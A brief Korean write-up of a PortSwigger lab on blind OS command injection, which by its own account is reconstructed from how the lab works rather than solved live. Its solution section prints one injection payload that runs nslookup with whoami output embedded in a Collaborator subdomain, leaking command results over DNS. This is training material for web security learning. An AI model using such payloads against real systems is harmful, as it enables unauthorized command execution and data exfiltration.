# OOB로 데이터를 유출하는 Blind OS 명령어 인젝션

- 원문: [Lab](https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

OOB 채널로 명령 결과를 유출.

## 풀이

```
& nslookup `whoami`.COLLABORATOR &
```

서브도메인에 `whoami` 결과가 실려 Collaborator 로그에 남는다.

## 포인트

- 백틱/$()로 결과를 서브도메인에 삽입.
